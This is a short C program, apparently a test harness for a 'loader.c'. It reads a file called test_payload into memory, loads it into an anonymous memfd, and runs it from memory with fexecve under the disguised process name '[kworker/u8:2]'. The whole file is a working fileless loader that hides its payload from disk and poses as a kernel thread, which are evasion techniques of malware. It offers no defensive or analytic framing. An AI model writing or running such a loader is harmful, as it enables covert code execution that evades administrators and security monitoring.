#define _GNU_SOURCE
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>
#include <sys/syscall.h>
#include <linux/memfd.h>
#include <fcntl.h>
#include <sys/wait.h>

extern char **environ;

static int create_memfd(const char *name) {
  return (int)syscall(SYS_memfd_create, name, MFD_CLOEXEC);
}

int main(int argc, char *argv[]) {
    // Simulate what loader.c does
    char *default_envp[] = {NULL};
    char **real_envp = default_envp; // passing explicit empty env

    // Load payload
    FILE *f = fopen("./test_payload", "rb");
    if (!f) { perror("fopen"); return 1; }
    fseek(f, 0, SEEK_END);
    long fsize = ftell(f);
    fseek(f, 0, SEEK_SET);
    char *buf = malloc(fsize);
    fread(buf, 1, fsize, f);
    fclose(f);

    int memfd = create_memfd("test_memfd");
    write(memfd, buf, fsize);
    
    pid_t child = fork();
    if (child == 0) {
        char *args[] = {"[kworker/u8:2]", NULL};
        fexecve(memfd, args, real_envp);
        perror("fexecve");
        exit(1);
    }
    
    int status;
    waitpid(child, &status, 0);
    printf("Child exited with status: %d\n", WEXITSTATUS(status));
    return 0;
}
